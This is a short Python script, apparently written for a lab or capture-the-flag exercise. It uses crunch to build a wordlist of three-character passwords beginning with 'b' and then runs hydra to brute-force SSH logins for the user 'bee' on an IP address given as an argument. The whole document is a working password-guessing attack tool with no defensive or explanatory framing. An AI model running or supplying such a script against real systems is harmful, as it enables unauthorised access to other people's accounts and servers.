import subprocess   

crunch_command = [

"crunch",
"3",
"3",
"-t", 
"b@@",
"-o",
"bee.txt"
]

subprocess.run(crunch_command)





import subprocess    
import re   
import sys   
ip_address = sys.argv[1]

command = ["hydra", "-l", "bee", "-P", "bee.txt", f"ssh://{ip_address}:22"]
result1 = subprocess.run(command, capture_output=True,text=True)

print(result1.stdout)


